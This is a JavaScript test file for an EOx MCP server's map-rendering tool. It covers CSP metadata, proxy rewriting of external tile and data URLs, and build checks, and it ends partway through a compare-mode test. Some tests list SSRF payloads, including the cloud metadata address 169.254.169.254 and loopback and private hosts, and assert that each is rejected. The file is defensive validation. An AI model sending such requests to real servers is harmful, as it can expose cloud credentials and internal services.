import { describe, it } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import { fileURLToPath } from "node:url";
import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { MCP_APP_RESOURCE_MIME_TYPE } from "@eox/elements-mcp-app";
import { DEFAULT_EOX_MCP_PUBLIC_URL } from "../proxy.js";
import {
  DEFAULT_EOX_MCP_CONNECT_DOMAINS,
  EOX_APP_RESOURCE_URI,
  getEoxAppCspMeta,
  registerEoxUiApp,
  RENDER_EOX_UI_INPUT_SCHEMA,
  validateRenderEoxUiPayload,
} from "../ui-resource.js";
import {
  geotiffCspVitePlugin,
  numcodecsCspVitePlugin,
} from "../vite.ui.config.js";

const distHtmlPath = fileURLToPath(
  new URL("../dist/index.html", import.meta.url),
);
const uiMainPath = fileURLToPath(new URL("../ui/main.js", import.meta.url));

describe("mcp-server interactive EOxElements MCP App (render_eox_ui)", () => {
  it("registers ui://eox-elements/app.html with proxy <meta> tags, strict-CSP metadata, and automatic proxy URL rewriting", async () => {
    const prevPublicUrl = process.env.EOX_MCP_PUBLIC_URL;
    delete process.env.EOX_MCP_PUBLIC_URL;
    try {
      const server = new McpServer(
        { name: "eox-elements-test", version: "1.0.0" },
        { capabilities: { tools: { call: {} }, resources: {} } },
      );
      registerEoxUiApp(server, {
        cspOrigins: ["https://earth-search.aws.element84.com"],
        proxyBaseUrl: "http://localhost:3000",
      });

      const client = new Client({ name: "test-client", version: "1.0.0" });
      const [clientTransport, serverTransport] =
        InMemoryTransport.createLinkedPair();

      await Promise.all([
        server.connect(serverTransport),
        client.connect(clientTransport),
      ]);

      const { resources } = await client.listResources();
      const uiRes = resources.find((r) => r.uri === EOX_APP_RESOURCE_URI);
      assert.ok(uiRes);
      assert.equal(uiRes.mimeType, MCP_APP_RESOURCE_MIME_TYPE);

      const { tools } = await client.listTools();
      const renderTool = tools.find((t) => t.name === "render_eox_ui");
      assert.ok(renderTool);
      assert.equal(renderTool._meta?.ui?.resourceUri, EOX_APP_RESOURCE_URI);
      assert.deepEqual(renderTool.annotations, {
        readOnlyHint: true,
        destructiveHint: false,
        idempotentHint: true,
        openWorldHint: false,
      });

      const readResult = await client.readResource({
        uri: EOX_APP_RESOURCE_URI,
      });
      assert.equal(readResult.contents.length, 1);
      assert.equal(readResult.contents[0].mimeType, MCP_APP_RESOURCE_MIME_TYPE);
      const servedHtml = readResult.contents[0].text;
      assert.ok(servedHtml.includes("<eox-mcp-app"));
      assert.ok(
        servedHtml.includes(
          '<meta name="eox-external-fonts" content="false" />',
        ),
      );
      assert.ok(
        servedHtml.includes(
          '<meta name="eox-mcp-proxy-base" content="http://localhost:3000" />',
        ),
      );
      assert.ok(
        servedHtml.includes(
          'name="eox-mcp-direct-origins" content="https://tiles.maps.eox.at,https://s2maps-tiles.eu,https://earth-search.aws.element84.com,https://s3.explorer.eopf.copernicus.eu"',
        ),
      );
      assert.deepEqual(
        readResult.contents[0]._meta,
        getEoxAppCspMeta(["https://earth-search.aws.element84.com"], {
          proxyBaseUrl: "http://localhost:3000",
        }),
      );

      const mapCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          title: "Vienna Basin",
          bbox: [16.05, 48.05, 16.7, 48.38],
          layerControl: { tools: ["legend"], toolsAutoExpand: true },
        },
      });
      assert.equal(mapCall.structuredContent.title, "Vienna Basin");
      assert.deepEqual(mapCall.structuredContent.layerControl, {
        tools: ["legend"],
        toolsAutoExpand: true,
      });

      const a2uiCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          components: [
            {
              id: "root",
              component: "EOxMapWorkspace",
              children: ["m", "lc"],
            },
            { id: "m", component: "EOxMap", slot: "map", zoom: 8 },
            { id: "lc", component: "EOxLayercontrol", slot: "sidebar" },
          ],
        },
      });
      assert.equal(a2uiCall.structuredContent.components.length, 3);

      // Canonical EOxMaps tile_url stays direct (zero-hop)
      const canonicalTileCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          tile_url:
            "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
          center: [16.37, 48.21],
          zoom: 7,
        },
      });
      assert.equal(canonicalTileCall.isError, undefined);
      assert.equal(
        canonicalTileCall.structuredContent.tile_url,
        "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
      );

      // Non-allowlisted public https:// tile origin is automatically rewritten via /proxy/https/...
      const proxiedTileCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          tile_url: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
          center: [16.37, 48.21],
          zoom: 7,
        },
      });
      assert.equal(proxiedTileCall.isError, undefined);
      assert.equal(
        proxiedTileCall.structuredContent.tile_url,
        "http://localhost:3000/proxy/https/tile.openstreetmap.org/{z}/{x}/{y}.png",
      );

      // SSRF private/metadata target returns isError: true
      const ssrfCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          tile_url: "https://169.254.169.254/latest/meta-data/",
        },
      });
      assert.equal(ssrfCall.isError, true);
      assert.ok(ssrfCall.content[0].text.includes("SSRF"));

      // Empty payload returns isError: true with fix hint
      const emptyCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {},
      });
      assert.equal(emptyCall.isError, true);
      assert.ok(
        emptyCall.content[0].text.includes("Could not determine UI mode"),
      );

      // Dangling A2UI child reference returns isError: true
      const badA2uiCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          components: [
            { id: "root", component: "Card", child: "missing_child" },
          ],
        },
      });
      assert.equal(badA2uiCall.isError, true);
      assert.ok(badA2uiCall.content[0].text.includes("missing_child"));

      // 3D globe projection returns isError: true
      const globeCall = await client.callTool({
        name: "render_eox_ui",
        arguments: {
          projection: "globe",
          center: [16.37, 48.21],
          zoom: 4,
        },
      });
      assert.equal(globeCall.isError, true);
      assert.ok(globeCall.content[0].text.includes("globe"));

      // Verify mcp-server/index.js keeps ui://eox-elements/app.html as sole ui:// resource
      const indexSrc = fs.readFileSync(
        fileURLToPath(new URL("../index.js", import.meta.url)),
        "utf8",
      );
      assert.ok(!indexSrc.includes("EOX_PREVIEW_RESOURCE_URI"));
      assert.ok(!indexSrc.includes("registerEoxPreviewResource"));
      assert.ok(
        indexSrc.includes('app.use("/proxy", createDataProxyMiddleware())'),
      );

      await Promise.all([client.close(), server.close()]);
    } finally {
      if (prevPublicUrl !== undefined) {
        process.env.EOX_MCP_PUBLIC_URL = prevPublicUrl;
      }
    }
  });

  it("includes direct origins and proxyBaseUrl in default getEoxAppCspMeta() connectDomains and resourceDomains", () => {
    const prevCsp = process.env.EOX_MCP_CSP_ORIGINS;
    const prevPub = process.env.EOX_MCP_PUBLIC_URL;
    delete process.env.EOX_MCP_CSP_ORIGINS;
    delete process.env.EOX_MCP_PUBLIC_URL;
    try {
      const meta = getEoxAppCspMeta();
      assert.ok(
        DEFAULT_EOX_MCP_CONNECT_DOMAINS.includes(
          "https://s3.explorer.eopf.copernicus.eu",
        ),
      );
      assert.ok(
        meta.ui.csp.connectDomains.includes("https://tiles.maps.eox.at"),
      );
      assert.ok(meta.ui.csp.connectDomains.includes("https://s2maps-tiles.eu"));
      assert.ok(
        meta.ui.csp.connectDomains.includes(
          "https://s3.explorer.eopf.copernicus.eu",
        ),
      );
      assert.ok(
        meta.ui.csp.connectDomains.includes(DEFAULT_EOX_MCP_PUBLIC_URL),
      );
      assert.ok(
        meta.ui.csp.resourceDomains.includes(DEFAULT_EOX_MCP_PUBLIC_URL),
      );
    } finally {
      if (prevCsp !== undefined) process.env.EOX_MCP_CSP_ORIGINS = prevCsp;
      if (prevPub !== undefined) process.env.EOX_MCP_PUBLIC_URL = prevPub;
    }
  });

  it("keeps allowlisted origins direct, rewrites arbitrary public https:// GeoZarr/COG/STAC/XYZ/WMS/FlatGeoBuf/MapboxStyle/A2UI URLs, rejects SSRF, and supports proxyEnabled: false opt-out", () => {
    const prevCsp = process.env.EOX_MCP_CSP_ORIGINS;
    const prevPub = process.env.EOX_MCP_PUBLIC_URL;
    delete process.env.EOX_MCP_CSP_ORIGINS;
    delete process.env.EOX_MCP_PUBLIC_URL;
    try {
      const defaultCspMeta = getEoxAppCspMeta();
      const eopfZarrUrl =
        "https://s3.explorer.eopf.copernicus.eu/esa-zarr-sentinel-explorer-fra/tests-output/sentinel-2-l2a/S2C_MSIL2A_20260815T101021_N0512_R022_T32TQR_20260815T152913.zarr/measurements/reflectance";

      const rawHybridPayload = {
        center: [11.3, 45.5],
        zoom: 9,
        tile_url: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
        geojson: "https://d2ad6b4ur7yvpq.cloudfront.net/naturalearth.geojson",
        layers: [
          {
            type: "Tile",
            properties: { id: "basemap", title: "EOX Terrain Light" },
            source: {
              type: "XYZ",
              url: "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
            },
          },
          {
            type: "WebGLTile",
            properties: { id: "eopf-zarr", title: "Direct EOPF GeoZarr" },
            source: {
              type: "GeoZarr",
              url: eopfZarrUrl,
              bands: ["b04", "b03", "b02"],
            },
          },
          {
            type: "WebGLTile",
            properties: { id: "arbitrary-zarr", title: "External GeoZarr" },
            source: {
              type: "GeoZarr",
              url: "https://osc.earthcode.eox.at/data/cube.zarr/measurements/reflectance",
            },
          },
          {
            type: "WebGLTile",
            properties: { id: "arbitrary-cog", title: "External COG" },
            source: {
              type: "GeoTIFF",
              sources: [
                {
                  url: "https://sentinel-cogs.s3.us-west-2.amazonaws.com/sentinel-s2-l2a-cogs/TCI.tif",
                  overviews: [
                    "https://sentinel-cogs.s3.us-west-2.amazonaws.com/sentinel-s2-l2a-cogs/TCI.tif.ovr",
                  ],
                },
              ],
            },
          },
          {
            type: "STAC",
            properties: { id: "arbitrary-stac" },
            url: "https://earth-search.aws.element84.com/v1/collections/sentinel-2-l2a/items/S2A",
          },
          {
            type: "Vector",
            properties: { id: "arbitrary-fgb" },
            source: {
              type: "FlatGeoBuf",
              url: "https://flatgeobuf.org/test/data/countries.fgb",
            },
          },
          {
            type: "Tile",
            properties: { id: "arbitrary-wms" },
            source: {
              type: "TileWMS",
              url: "https://ahocevar.com/geoserver/wms?BBOX={bbox-epsg-3857}",
            },
          },
          {
            type: "MapboxStyle",
            properties: { id: "arbitrary-mbs" },
            mapboxStyle: {
              version: 8,
              sprite: "https://demotiles.maplibre.org/styles/osm-bright/sprite",
              glyphs:
                "https://demotiles.maplibre.org/font/{fontstack}/{range}.pbf",
              sources: {
                openmaptiles: {
                  type: "vector",
                  tiles: [
                    "https://demotiles.maplibre.org/tiles/{z}/{x}/{y}.pbf",
                  ],
                },
              },
              layers: [],
            },
          },
        ],
      };

      const res = validateRenderEoxUiPayload(rawHybridPayload, defaultCspMeta);
      assert.equal(res.valid, true);

      // Verify caller input was NOT mutated
      assert.equal(
        rawHybridPayload.tile_url,
        "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
      );
      assert.equal(
        /** @type {any} */ (rawHybridPayload.layers[2].source).url,
        "https://osc.earthcode.eox.at/data/cube.zarr/measurements/reflectance",
      );

      // Verify direct zero-hop origins stayed untouched
      const outLayers = /** @type {any[]} */ (res.payload.layers);
      assert.equal(
        outLayers[0].source.url,
        "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
      );
      assert.equal(outLayers[1].source.url, eopfZarrUrl);

      // Verify external public https:// origins were rewritten cleanly with unescaped templates
      assert.equal(
        res.payload.tile_url,
        "https://elements.mcp.eox.at/proxy/https/tile.openstreetmap.org/{z}/{x}/{y}.png",
      );
      assert.equal(
        res.payload.geojson,
        "https://elements.mcp.eox.at/proxy/https/d2ad6b4ur7yvpq.cloudfront.net/naturalearth.geojson",
      );
      assert.equal(
        outLayers[2].source.url,
        "https://elements.mcp.eox.at/proxy/https/osc.earthcode.eox.at/data/cube.zarr/measurements/reflectance",
      );
      assert.equal(
        outLayers[3].source.sources[0].url,
        "https://elements.mcp.eox.at/proxy/https/sentinel-cogs.s3.us-west-2.amazonaws.com/sentinel-s2-l2a-cogs/TCI.tif",
      );
      assert.equal(
        outLayers[3].source.sources[0].overviews[0],
        "https://elements.mcp.eox.at/proxy/https/sentinel-cogs.s3.us-west-2.amazonaws.com/sentinel-s2-l2a-cogs/TCI.tif.ovr",
      );
      assert.equal(
        outLayers[4].url,
        "https://elements.mcp.eox.at/proxy/https/earth-search.aws.element84.com/v1/collections/sentinel-2-l2a/items/S2A",
      );
      assert.equal(
        outLayers[5].source.url,
        "https://elements.mcp.eox.at/proxy/https/flatgeobuf.org/test/data/countries.fgb",
      );
      assert.equal(
        outLayers[6].source.url,
        "https://elements.mcp.eox.at/proxy/https/ahocevar.com/geoserver/wms?BBOX={bbox-epsg-3857}",
      );
      assert.equal(
        outLayers[7].mapboxStyle.sprite,
        "https://elements.mcp.eox.at/proxy/https/demotiles.maplibre.org/styles/osm-bright/sprite",
      );
      assert.equal(
        outLayers[7].mapboxStyle.glyphs,
        "https://elements.mcp.eox.at/proxy/https/demotiles.maplibre.org/font/{fontstack}/{range}.pbf",
      );
      assert.equal(
        outLayers[7].mapboxStyle.sources.openmaptiles.tiles[0],
        "https://elements.mcp.eox.at/proxy/https/demotiles.maplibre.org/tiles/{z}/{x}/{y}.pbf",
      );

      // Verify A2UI EOxMap layer URLs are rewritten in both components and normalized stream
      const validA2ui = validateRenderEoxUiPayload(
        {
          components: [
            {
              id: "root",
              component: "EOxMapWorkspace",
              children: ["zarr_map", "zarr_lc"],
            },
            {
              id: "zarr_map",
              component: "EOxMap",
              slot: "map",
              layers: [
                {
                  type: "WebGLTile",
                  properties: { id: "s2-zarr", title: "GeoZarr" },
                  source: {
                    type: "GeoZarr",
                    url: "https://s3.eu-central-1.amazonaws.com/bucket/cube.zarr",
                  },
                },
              ],
            },
            { id: "zarr_lc", component: "EOxLayercontrol", slot: "sidebar" },
          ],
        },
        defaultCspMeta,
        { proxyBaseUrl: "http://localhost:3000" },
      );
      assert.equal(validA2ui.valid, true);
      const a2uiComps = /** @type {any[]} */ (validA2ui.payload.components);
      assert.equal(
        a2uiComps[1].layers[0].source.url,
        "http://localhost:3000/proxy/https/s3.eu-central-1.amazonaws.com/bucket/cube.zarr",
      );
      const streamComps = /** @type {any[]} */ (validA2ui.payload.stream)[1]
        .updateComponents.components;
      const streamMap = streamComps.find(
        (/** @type {any} */ c) => c.id === "zarr_map",
      );
      assert.equal(
        streamMap.layers[0].source.url,
        "http://localhost:3000/proxy/https/s3.eu-central-1.amazonaws.com/bucket/cube.zarr",
      );

      // Verify SSRF and insecure http:// targets are always rejected even with proxy enabled
      const ssrfPayloads = [
        { tile_url: "https://169.254.169.254/latest/meta-data/" },
        { tile_url: "https://127.0.0.1/tiles/{z}/{x}/{y}.png" },
        { tile_url: "https://10.0.0.1/tiles/{z}/{x}/{y}.png" },
        { tile_url: "https://[::1]/tiles/{z}/{x}/{y}.png" },
        { tile_url: "https://[::ffff:169.254.169.254]/latest/meta-data/" },
        { tile_url: "https://localhost:8080/tiles/{z}/{x}/{y}.png" },
        { geojson: "http://internal/secret.geojson" },
        { geojson: "http://example.org/insecure.geojson" },
        {
          tile_url:
            "https://elements.mcp.eox.at/proxy/https/169.254.169.254/latest/meta-data/",
        },
      ];
      for (const badPayload of ssrfPayloads) {
        const check = validateRenderEoxUiPayload(badPayload, defaultCspMeta);
        assert.equal(
          check.valid,
          false,
          `Expected payload ${JSON.stringify(badPayload)} to be rejected`,
        );
      }

      // Verify strict non-proxied opt-out mode ({ proxyEnabled: false } / { proxyBaseUrl: null })
      const strictCspMeta = getEoxAppCspMeta(undefined, {
        proxyEnabled: false,
      });
      const blockedZarr = validateRenderEoxUiPayload(
        {
          layers: [
            {
              type: "WebGLTile",
              properties: { id: "untrusted-zarr" },
              source: {
                type: "GeoZarr",
                url: "https://untrusted.zarr.example.org/cube.zarr",
              },
            },
          ],
        },
        strictCspMeta,
        { proxyEnabled: false },
      );
      assert.equal(blockedZarr.valid, false);
      assert.ok(
        blockedZarr.errors.some(
          (e) =>
            e.includes("Blocked by strict CSP") &&
            e.includes("layers[0].source.url"),
        ),
      );

      const blockedCog = validateRenderEoxUiPayload(
        {
          layers: [
            {
              type: "WebGLTile",
              properties: { id: "untrusted-cog" },
              source: {
                type: "GeoTIFF",
                sources: [{ url: "https://untrusted.cog.example.org/tci.tif" }],
              },
            },
          ],
        },
        strictCspMeta,
        { proxyBaseUrl: null },
      );
      assert.equal(blockedCog.valid, false);
      assert.ok(
        blockedCog.errors.some((e) =>
          e.includes("layers[0].source.sources[0].url"),
        ),
      );
    } finally {
      if (prevCsp !== undefined) process.env.EOX_MCP_CSP_ORIGINS = prevCsp;
      if (prevPub !== undefined) process.env.EOX_MCP_PUBLIC_URL = prevPub;
    }
  });

  it("produces a self-contained single-file dist/index.html with advancedLayersAndSources, runtime proxy interceptor, and zero external font imports", () => {
    const uiMainSrc = fs.readFileSync(uiMainPath, "utf8");
    assert.ok(
      uiMainSrc.includes("./proxy-fetch.js"),
      "mcp-server/ui/main.js must import ./proxy-fetch.js first",
    );
    assert.ok(
      uiMainSrc.includes("@eox/map/src/plugins/advancedLayersAndSources"),
      "mcp-server/ui/main.js must import @eox/map/src/plugins/advancedLayersAndSources",
    );

    assert.ok(
      fs.existsSync(distHtmlPath),
      "dist/index.html must exist after npm run build -w @eox/elements-mcp-server",
    );
    const html = fs.readFileSync(distHtmlPath, "utf8");
    assert.ok(
      html.includes('<meta name="eox-external-fonts" content="false" />'),
    );
    assert.ok(html.includes("<eox-mcp-app"));
    assert.ok(html.includes("eox-mcp-proxy-base"));
    assert.ok(html.includes("eox-mcp-direct-origins"));
    assert.ok(
      html.includes("eoxMapAdvancedOlLayers"),
      "dist/index.html must register window.eoxMapAdvancedOlLayers (WebGLTile, STAC, MapboxStyle)",
    );
    assert.ok(
      html.includes("eoxMapAdvancedOlSources"),
      "dist/index.html must register window.eoxMapAdvancedOlSources (GeoZarr, GeoTIFF, FlatGeoBuf, WMTSCapabilities)",
    );
    assert.ok(html.includes("GeoZarr"));
    assert.ok(html.includes("WebGLTile"));
    assert.ok(html.includes("GeoTIFF Web Worker blocked or failed"));
    assert.ok(!html.includes("new_ called with constructor type"));
    assert.ok(!html.includes("materialdesignicons.min.css"));
    assert.ok(!html.includes('@import"https://eox.at/fonts/'));
    assert.ok(!html.includes("cdn.jsdelivr.net/npm/beercss"));
    assert.ok(!html.includes("?no-inline"));
  });

  it("strips Emscripten embind new Function() dynamic eval from numcodecs WASM codecs", () => {
    const plugin = numcodecsCspVitePlugin();
    for (const codec of ["zstd", "blosc", "lz4"]) {
      const codecPath = fileURLToPath(
        new URL(
          `../../node_modules/numcodecs/dist/${codec}.js`,
          import.meta.url,
        ),
      );
      const raw = fs.readFileSync(codecPath, "utf8");
      assert.ok(raw.includes("var b = Function;"));
      const transformed = plugin.transform(raw, codecPath);
      assert.equal(typeof transformed, "string");
      assert.ok(!transformed.includes("var b = Function;"));
      assert.ok(!transformed.includes("new_ called with constructor type"));
    }
    assert.equal(plugin.transform("const x = 1;", "/other/module.js"), null);
  });

  it("hardens geotiff Pool to fall back to main-thread decoding when strict-CSP worker-src blocks Web Workers", async () => {
    const plugin = geotiffCspVitePlugin();
    const poolPath = fileURLToPath(
      new URL(
        "../../node_modules/geotiff/dist-module/pool.js",
        import.meta.url,
      ),
    );
    const raw = fs.readFileSync(poolPath, "utf8");
    const transformed = /** @type {string} */ (plugin.transform(raw, poolPath));
    assert.equal(typeof transformed, "string");
    assert.ok(transformed.includes("GeoTIFF Web Worker blocked or failed"));
    assert.equal(plugin.transform("const x = 1;", "/other/module.js"), null);

    // Evaluate transformed Pool with mock main-thread getDecoder to verify both sync & async CSP fallbacks
    const compressionIndexUrl = new URL(
      "../../node_modules/geotiff/dist-module/compression/index.js",
      import.meta.url,
    ).href;
    const workerCreateUrl = new URL(
      "../../node_modules/geotiff/dist-module/worker/create.js",
      import.meta.url,
    ).href;
    const executableSource = transformed
      .replace("./compression/index.js", compressionIndexUrl)
      .replace("./worker/create.js", workerCreateUrl);
    const dataModuleUrl = `data:text/javascript;base64,${Buffer.from(executableSource).toString("base64")}`;
    const { default: CspSafePool } = await import(dataModuleUrl);

    const { deflateSync } = await import("node:zlib");
    const deflatedTile = deflateSync(Buffer.from([11, 22, 33, 44]));
    const makeDeflatedBuffer = () =>
      deflatedTile.buffer.slice(
        deflatedTile.byteOffset,
        deflatedTile.byteOffset + deflatedTile.byteLength,
      );

    // Case 1: createWorker() throws SecurityError synchronously (Firefox/Safari worker-src 'none')
    // Compression 8 (Deflate) has preferWorker(8) === true, verifying main-thread fallback
    const syncBlockedPool = new CspSafePool(2, () => {
      throw new Error("SecurityError: Worker blocked by worker-src 'none'");
    });
    assert.equal(syncBlockedPool.workerWrappers, null);
    const syncDecoder = syncBlockedPool.bindParameters(8, {
      tileWidth: 2,
      tileHeight: 2,
      planarConfiguration: 1,
      bitsPerSample: [8],
      predictor: 1,
    });
    const syncDecoded = await syncDecoder.decode(makeDeflatedBuffer());
    assert.deepEqual(Array.from(new Uint8Array(syncDecoded)), [11, 22, 33, 44]);

    // Case 2: createWorker() returns a Worker that emits an async error event (Chromium worker-src 'none')
    const deflatedBuffer = makeDeflatedBuffer();

    const asyncBlockedPool = new CspSafePool(1, () => {
      /** @type {Record<string, Array<(e: any) => void>>} */
      const listeners = { message: [], error: [] };
      return {
        addEventListener(
          /** @type {string} */ type,
          /** @type {(e: any) => void} */ fn,
        ) {
          (listeners[type] ||= []).push(fn);
        },
        postMessage() {
          queueMicrotask(() => {
            for (const fn of listeners.error) {
              fn({ message: "Blocked by Content-Security-Policy worker-src" });
            }
          });
        },
        terminate() {},
      };
    });
    const asyncDecoder = asyncBlockedPool.bindParameters(8, {
      tileWidth: 2,
      tileHeight: 2,
      planarConfiguration: 1,
      bitsPerSample: [8],
      predictor: 1,
    });
    const asyncDecoded = await asyncDecoder.decode(deflatedBuffer);
    assert.deepEqual(
      Array.from(new Uint8Array(asyncDecoded)),
      [11, 22, 33, 44],
    );
    assert.equal(asyncBlockedPool.workerWrappers, null);
  });

  it("exposes compare and EOxMapCompare in RENDER_EOX_UI_INPUT_SCHEMA without stripping compare fields", () => {
    const componentsDescription =
      RENDER_EOX_UI_INPUT_SCHEMA.shape.components.description || "";
    assert.ok(componentsDescription.includes("EOxMapCompare"));
    assert.ok(componentsDescription.includes("slot='map'"));

    const parsedCompare = RENDER_EOX_UI_INPUT_SCHEMA.parse({
      title: "Before & After",
      center: [16.37, 48.21],
      zoom: 11,
      compare: {
        first: {
          title: "2020",
          tile_url: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
        },
        second: {
          title: "2024",
          layers: [
            {
              type: "Tile",
              properties: { id: "s2", title: "S2 Cloudless" },
              source: {
                type: "XYZ",
                url: "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
              },
            },
          ],
        },
        value: 35,
        enabled: "true",
      },
    });
    assert.equal(parsedCompare.compare?.value, 35);
    assert.equal(parsedCompare.compare?.enabled, "true");
    assert.equal(
      /** @type {any} */ (parsedCompare.compare)?.first?.tile_url,
      "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
    );

    const parsedAliases = RENDER_EOX_UI_INPUT_SCHEMA.parse({
      leftLayers: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
      rightLayers: [
        {
          type: "Tile",
          properties: { id: "terrain" },
          source: {
            type: "XYZ",
            url: "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
          },
        },
      ],
      leftLabel: "OSM",
      rightLabel: "Terrain",
      compareValue: 60,
      compareEnabled: "second",
    });
    assert.equal(
      parsedAliases.leftLayers,
      "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
    );
    assert.equal(parsedAliases.leftLabel, "OSM");
    assert.equal(parsedAliases.rightLabel, "Terrain");
    assert.equal(parsedAliases.compareValue, 60);
    assert.equal(parsedAliases.compareEnabled, "second");

    const parsedA2uiCompare = RENDER_EOX_UI_INPUT_SCHEMA.parse({
      components: [
        {
          id: "root",
          component: "EOxMapWorkspace",
          children: ["cmp", "lc"],
        },
        {
          id: "cmp",
          component: "EOxMapCompare",
          slot: "map",
          value: 50,
          enabled: "true",
          children: ["map_a", "map_b"],
        },
        { id: "map_a", component: "EOxMap", slot: "first", zoom: 8 },
        { id: "map_b", component: "EOxMap", slot: "second", zoom: 8 },
        { id: "lc", component: "EOxLayercontrol", slot: "sidebar" },
      ],
    });
    assert.equal(parsedA2uiCompare.components?.length, 5);
  });

  it("validates and rewrites external URLs inside compare (first/second, left/right, array, compareLayers, leftLayers/rightLayers) and A2UI EOxMapCompare", () => {
    const prevCsp = process.env.EOX_MCP_CSP_ORIGINS;
    const prevPub = process.env.EOX_MCP_PUBLIC_URL;
    delete process.env.EOX_MCP_CSP_ORIGINS;
    delete process.env.EOX_MCP_PUBLIC_URL;
    try {
      const defaultCspMeta = getEoxAppCspMeta();

      // 1. compare: { first, second } with layers, tile_url, geojson, and string shorthand
      const firstSecondRes = validateRenderEoxUiPayload(
        {
          center: [16.37, 48.21],
          zoom: 10,
          compare: {
            first: {
              title: "OSM + GeoJSON",
              tile_url: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
              geojson:
                "https://d2ad6b4ur7yvpq.cloudfront.net/naturalearth.geojson",
            },
            second: {
              title: "EOxMaps + COG",
              layers: [
                {
                  type: "Tile",
                  properties: { id: "basemap" },
                  source: {
                    type: "XYZ",
                    url: "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
                  },
                },
                {
                  type: "WebGLTile",
                  properties: { id: "cog" },
                  source: {
                    type: "GeoTIFF",
                    sources: [
                      {
                        url: "https://sentinel-cogs.s3.us-west-2.amazonaws.com/sentinel-s2-l2a-cogs/TCI.tif",
                      },
                    ],
                  },
                },
              ],
            },
            value: 45,
          },
        },
        defaultCspMeta,
        { proxyBaseUrl: "http://localhost:3000" },
      );
      assert.equal(firstSecondRes.valid, true);
      assert.equal(firstSecondRes.mode, "map");
      const outCompare = /** @type {any} */ (firstSecondRes.payload.compare);
      assert.equal(
        outCompare.first.tile_url,
        "http://localhost:3000/proxy/https/tile.openstreetmap.org/{z}/{x}/{y}.png",
      );
      assert.equal(
        outCompare.first.geojson,
        "http://localhost:3000/proxy/https/d2ad6b4ur7yvpq.cloudfront.net/naturalearth.geojson",
      );
      assert.equal(
        outCompare.second.layers[0].source.url,
        "https://tiles.maps.eox.at/wmts/1.0.0/s2cloudless-2024_3857/default/g/{z}/{y}/{x}.jpg",
      );
      assert.equal(
        outCompare.second.layers[1].source.sources[0].url,
        "http://localhost:3000/proxy/https/sentinel-cogs.s3.us-west-2.amazonaws.com/sentinel-s2-l2a-cogs/TCI.tif",
      );

      // 2. compare: { left, right } with string URL shorthand and single layer object
      const leftRightRes = validateRenderEoxUiPayload(
        {
          compare: {
            left: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
            right: {
              type: "STAC",
              properties: { id: "stac" },
              url: "https://earth-search.aws.element84.com/v1/collections/sentinel-2-l2a/items/S2A",
            },
          },
        },
        defaultCspMeta,
        { proxyBaseUrl: "http://localhost:3000" },
      );
      assert.equal(leftRightRes.valid, true);
      const outLr = /** @type {any} */ (leftRightRes.payload.compare);
      assert.equal(
        outLr.left,
        "http://localhost:3000/proxy/https/tile.openstreetmap.org/{z}/{x}/{y}.png",
      );
      assert.equal(
        outLr.right.url,
        "http://localhost:3000/proxy/https/earth-search.aws.element84.com/v1/collections/sentinel-2-l2a/items/S2A",
      );

      // 3. leftLayers / rightLayers + compareLayers array
      const aliasesRes = validateRenderEoxUiPayload(
        {
          leftLayers: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
          rightLayers: [
            {
              type: "Vector",
              properties: { id: "fgb" },
              source: {
                type: "FlatGeoBuf",
                url: "https://flatgeobuf.org/test/data/countries.fgb",
              },
            },
          ],
          compareLayers: [
            "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
            "https://osc.earthcode.eox.at/data/cube.zarr/measurements/reflectance",
          ],
        },
        defaultCspMeta,
        { proxyBaseUrl: "http://localhost:3000" },
      );
      assert.equal(aliasesRes.valid, true);
      assert.equal(
        aliasesRes.payload.leftLayers,
        "http://localhost:3000/proxy/https/tile.openstreetmap.org/{z}/{x}/{y}.png",
      );
      assert.equal(
        /** @type {any[]} */ (aliasesRes.payload.rightLayers)[0].source.url,
        "http://localhost:3000/proxy/https/flatgeobuf.org/test/data/countries.fgb",
      );
      assert.equal(
        /** @type {any[]} */ (aliasesRes.payload.compareLayers)[0],
        "https://tiles.maps.eox.at/wmts/1.0.0/terrain-light_3857/default/g/{z}/{y}/{x}.jpg",
      );
      assert.equal(
        /** @type {any[]} */ (aliasesRes.payload.compareLayers)[1],
        "http://localhost:3000/proxy/https/osc.earthcode.eox.at/data/cube.zarr/measurements/reflectance",
      );

      // 4. A2UI EOxMapCompare with two EOxMap children
      const a2uiCompareRes = validateRenderEoxUiPayload(
        {
          components: [
            {
              id: "root",
              component: "EOxMapCompare",
              value: 50,
              enabled: "true",
              children: ["map_first", "map_second"],
            },
            {
              id: "map_first",
              component: "EOxMap",
              slot: "first",
              tile_url: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
            },
            {
              id: "map_second",
              component: "EOxMap",
